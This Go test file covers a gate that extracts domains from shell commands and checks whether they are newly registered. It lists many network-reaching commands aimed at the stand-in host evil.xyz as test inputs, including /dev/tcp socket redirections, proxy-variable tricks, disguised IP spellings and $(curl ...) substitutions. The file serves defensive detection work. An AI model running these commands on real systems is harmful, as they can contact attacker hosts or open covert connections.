package domainage

import (
	"context"
	"math/rand"
	"net/http"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"mvdan.cc/sh/v3/syntax"
)

// The gate is best effort: it names the hosts it can read and asks for anything it cannot.
// Every input below reaches a network, or could, by a route the extractor must not wave through.
func TestExtractDomainsFromCommand_should_Ask_When_TheProgramOrFormIsNotKnownLocal(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		// network clients the tables do not cover
		`openssl s_client -connect evil.xyz:443`,
		`socat - TCP:evil.xyz:80`,
		`ping evil.xyz`, `dig evil.xyz`, `nslookup evil.xyz`, `nmap evil.xyz`, `lynx evil.xyz`,
		`aria2c https://evil.xyz/f`, `lftp evil.xyz`, `mosh evil.xyz`,
		`busybox wget evil.xyz`, `busybox nc evil.xyz 80`,
		`docker pull evil.xyz/img`, `docker run evil.xyz/img`,
		`go get evil.xyz/mod`, `go install evil.xyz/mod@latest`, `go run evil.xyz/mod@latest`,
		`npm install --registry https://evil.xyz pkg`, `pip install -i https://evil.xyz pkg`,
		`brew tap evil/xyz`, `aws s3 cp s3://bucket/x .`,
		// wrappers the extractor does not know
		`stdbuf -o0 curl evil.xyz`, `setsid curl evil.xyz`, `watch curl evil.xyz`, `strace curl evil.xyz`,
		`flock /tmp/l curl evil.xyz`, `proxychains curl evil.xyz`, `parallel curl ::: evil.xyz`,
		`script -c 'curl evil.xyz' /dev/null`, `su -c 'curl evil.xyz'`,
		// redirections that open a socket
		`echo hi > /dev/tcp/evil.xyz/80`, `cat < /dev/udp/evil.xyz/53`, `echo x >/dev/tcp/1.2.3.4/80`,
		// interpreters, scripts, builds
		`python -c "import socket"`, `perl -e 'use IO::Socket'`, `ruby -e 'require "socket"'`, `php -r 'fsockopen()'`,
		`./script.sh`, `make deploy`, `awk 'BEGIN{system("x")}'`, `sed -e 's/a/b/e' f`, `tar xzf a.tgz`,
		// numeric and short IP forms
		`curl http://134744072/`, `curl http://0x08080808/`, `curl http://8.8.2056/`, `curl http://1.2.3/`,
		`curl http://0x8.0x8.0x8.0x8/`, `curl http://010.8.8.8/`, `ssh 2001:4860:4860::8888`,
		`ssh root@2001:4860:4860::8888 uptime`, `curl http://[2001:4860:4860::8888]/`,
		`curl http://[::ffff:8.8.8.8]/`, `curl http://8.8.8.8:8080/`,
		// proxy environment before a client
		`https_proxy=evil.xyz:3128 curl https://github.com/`, `ALL_PROXY=evil.xyz curl https://github.com/`,
		`env http_proxy=evil.xyz curl https://github.com/`, `HTTPS_PROXY=http://evil.xyz curl x`,
		`GIT_SSH_COMMAND='ssh -J evil.xyz' git clone github.com:o/r`,
		// other spellings of a host
		"curl https://evil。xyz/", `curl //evil.xyz`, `curl http:///evil.xyz`, `curl http:evil.xyz`,
		`curl intranet`, `curl http://intranet/`, `ssh buildbox`, `curl http://[::1`,
		// plain bugs
		`sftp evil.xyz`, `sftp deploy@evil.xyz`, `sftp deploy@evil.xyz:/tmp`,
		// git outside the known subcommands
		`git archive --remote=ssh://evil.xyz/r HEAD`, `git lfs pull`, `git svn clone https://evil.xyz/r`,
		`git send-email --to a@b.c f.patch`, `git bundle create x`, `git remote set-url origin https://evil.xyz/r`,
		`git remote add o evil.xyz:r`, `git clone 'ext::ssh evil.xyz'`, `git fetch 'ext::ssh evil.xyz'`,
		`git submodule update --init`, `git config --get remote.origin.url`, `git $x clone`, `git foo`,
	} {
		assert.NotEmpty(t, ExtractDomainsFromCommand(command), command)
		assert.True(t, anyUnverified(ExtractDomainsFromCommand(command)) || asks(ExtractDomainsFromCommand(command), "evil.xyz"), command)
	}
}

func anyUnverified(domains []string) bool {
	for _, d := range domains {
		if strings.Contains(d, "$") {
			return true
		}
	}
	return false
}

func TestExtractDomainsFromCommand_should_ReadTheHost_When_ItIsSpelledUnusually(t *testing.T) {
	t.Parallel()
	for command, want := range map[string]string{
		"curl https://evil。xyz/":         "evil.xyz",
		"curl https://evil．xyz/":         "evil.xyz",
		`curl //evil.xyz/x`:              "evil.xyz",
		`curl http:///evil.xyz/x`:        "evil.xyz",
		`curl http:evil.xyz`:             "evil.xyz",
		`curl https://EVIL.XYZ./x`:       "evil.xyz",
		`curl https://xn--bcher-kva.xyz`: "xn--bcher-kva.xyz",
		"curl https://bücher.xyz":        "xn--bcher-kva.xyz",
		`sftp deploy@box.evil.xyz`:       "evil.xyz",
		`sftp box.evil.xyz`:              "evil.xyz",
	} {
		assert.Contains(t, ExtractDomainsFromCommand(command), want, command)
	}
}

func TestExtractDomainsFromCommand_should_NotAsk_When_TheAddressIsLocal(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`curl http://127.0.0.1:8080/`, `curl http://127.1/`, `curl http://0177.0.0.1/`, `curl http://2130706433/`,
		`curl http://0x7f000001/`, `curl http://10.1.2.3/`, `curl http://192.168.1.1/`, `curl -g 'http://[::1]:80/'`,
		`ssh ::1`, `curl http://169.254.1.1/`,
	} {
		assert.Empty(t, ExtractDomainsFromCommand(command), command)
	}
}

// localCommands never reach a network on their own and need no look-up.
func TestExtractDomainsFromCommand_should_StaySilent_When_EveryCommandIsKnownLocal(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`ls -la && pwd`, `cd src && go build ./... && go test ./...`, `go vet ./... ; go fmt ./...`,
		`git status`, `git diff HEAD~1`, `git log --oneline -5`, `git add -A && git commit -m "fix"`,
		`git branch -a`, `git checkout -b topic`, `git show HEAD`,
		`mkdir -p out && touch out/a && cp a b && mv b c && rm c`, `cat a | head -3 | wc -l`,
		`grep -rn foo . | head`, `rg foo src`, `echo "$HOME"`, `printf '%s\n' hi`,
		`for f in *.go; do cat "$f"; done`, `if [ -f x ]; then echo y; fi`, `echo $(pwd)`, `(cd a && ls)`,
		"cat <<EOF\nhello\nEOF", `echo hi > out.txt`,
	} {
		assert.Empty(t, ExtractDomainsFromCommand(command), command)
	}
}

func TestExtractDomainsFromCommand_should_Ask_When_AKnownLocalProgramCanRunOthers(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`find . -exec curl evil.xyz {} \;`, `find . -execdir sh -c x {} +`, `find . -ok rm {} \;`,
		`rg --pre ./x foo`, `rg $opts foo`, `sort --compress-program=./x f`,
		`go test -exec ./x ./...`, `go build -toolexec ./x ./...`, `go test -vet=off -vettool ./x`, `go $sub`,
		`cat $(curl evil.xyz)`, `echo $(wget -qO- evil.xyz)`, `ls | xargs curl`, `x=$(curl evil.xyz)`,
		`FOO=$(curl evil.xyz) ls`, `ls "$(curl evil.xyz)"`, "ls `curl evil.xyz`",
	} {
		assert.True(t, anyUnverified(ExtractDomainsFromCommand(command)) || asks(ExtractDomainsFromCommand(command), "evil.xyz"), command)
	}
}

// localAllowlist mirrors the programs the extractor treats as local, written out again
// so the property below does not depend on the extractor's own table.
var localAllowlist = map[string]bool{
	"ls": true, "cat": true, "echo": true, "pwd": true, "cd": true, "grep": true, "rg": true, "mkdir": true,
	"touch": true, "rm": true, "cp": true, "mv": true, "head": true, "tail": true, "wc": true,
	"go": true, "git": true, "printf": true, "true": true, "false": true,
	"test": true, "[": true, "jq": true, "sleep": true, "chmod": true, "date": true, "which": true, "whoami": true, "diff": true, "basename": true, "dirname": true,
}

var knownClients = map[string]bool{
	"curl": true, "wget": true, "ssh": true, "scp": true, "sftp": true, "rsync": true, "nc": true, "ncat": true,
	"telnet": true, "ftp": true, "http": true, "https": true, "xh": true, "sudo": true, "env": true,
	"time": true, "nohup": true, "nice": true, "timeout": true, "doas": true,
}

// silentOnlyForKnownPrograms is the property the gate rests on: a command that yields no
// hosts at all has only programs from the allowlist or the parsed clients.
func silentOnlyForKnownPrograms(t *testing.T, command string) {
	t.Helper()
	if len(ExtractDomainsFromCommand(command)) > 0 {
		return
	}
	file, err := syntax.NewParser().Parse(strings.NewReader(command), "")
	if err != nil {
		t.Fatalf("silent for a command that does not parse: %q", command)
	}
	syntax.Walk(file, func(node syntax.Node) bool {
		call, ok := node.(*syntax.CallExpr)
		if !ok || len(call.Args) == 0 {
			return true
		}
		name := newWord(call.Args[0])
		base := name.text[strings.LastIndex(name.text, "/")+1:]
		if name.dynamic || (!localAllowlist[base] && !knownClients[base]) {
			t.Fatalf("silent for %q though %q is not a known program", command, name.text)
		}
		return true
	})
}

func TestExtractDomainsFromCommand_should_OnlyStaySilent_When_EveryProgramIsKnown(t *testing.T) {
	t.Parallel()
	programs := []string{"ls", "cat", "curl", "git", "go", "rm", "openssl", "socat", "python3", "make", "xargs", "sh", "ssh", "nc",
		"./run.sh", "$P", "stdbuf", "tar", "awk", "sed", "docker", "ping", "echo", "find", "true"}
	args := []string{"", "a", "-x", "http://evil.xyz", "evil.xyz", "http://127.0.0.1", "$V", "$(ls)", "status", "clone x", "-exec x", "'q'", `"$A"`, "8.8.8.8", "10.0.0.1"}
	seps := []string{" && ", " ; ", " | ", " || ", "\n"}
	rng := rand.New(rand.NewSource(5))
	for range 4000 {
		count := 1 + rng.Intn(3)
		parts := make([]string, 0, count)
		for range count {
			parts = append(parts, programs[rng.Intn(len(programs))]+" "+args[rng.Intn(len(args))])
		}
		silentOnlyForKnownPrograms(t, strings.Join(parts, seps[rng.Intn(len(seps))]))
	}
}

func FuzzExtractDomainsFromCommand(f *testing.F) {
	for _, seed := range []string{"ls", "curl evil.xyz", "git status", "x | y", "a=b c", "echo $(ls)", "cat <<E\nx\nE"} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, command string) {
		if _, err := syntax.NewParser().Parse(strings.NewReader(command), ""); err != nil {
			if len(ExtractDomainsFromCommand(command)) == 0 {
				t.Fatalf("silent for a command that does not parse: %q", command)
			}
			return
		}
		silentOnlyForKnownPrograms(t, command)
	})
}

// A name under a shared suffix (github.io, ngrok.io, herokuapp.com) is registered by whoever
// claims it there; RDAP has no record of it, so "no answer" says nothing about its age.
func TestIsNewlyRegistered_should_BeUnverified_When_TheNameIsUnderASharedSuffix(t *testing.T) {
	t.Parallel()
	d, calls := countingChecker(func() (*http.Response, error) { return established() })
	for _, host := range []string{"foo.github.io", "abc123.ngrok.io", "app.herokuapp.com", "x.pages.dev", "y.vercel.app"} {
		_, err := d.IsNewlyRegistered(context.Background(), host)
		assert.Error(t, err, host)
		_, known := d.Cached(host)
		assert.False(t, known, host)
		d.Prefetch(host)
	}
	assert.Zero(t, calls.Load())
	_, err := d.IsNewlyRegistered(context.Background(), "plain.xyz")
	assert.NoError(t, err, "an ordinary registered name is still looked up")
	assert.EqualValues(t, 1, calls.Load())
}

func TestIsNewlyRegistered_should_NotHangLaterCallers_When_ALookupPanics(t *testing.T) {
	t.Parallel()
	var panicOnce sync.Once
	d := NewDomainAgeChecker(true)
	d.SetTransport(rdapFunc(func(*http.Request) (*http.Response, error) {
		panicOnce.Do(func() { panic("boom") })
		return established()
	}))
	func() {
		defer func() { _ = recover() }()
		_, _ = d.IsNewlyRegistered(context.Background(), "p.xyz")
	}()
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	_, err := d.IsNewlyRegistered(ctx, "p.xyz")
	assert.NoError(t, err)
	d.mu.RLock()
	defer d.mu.RUnlock()
	assert.Empty(t, d.flights)
}
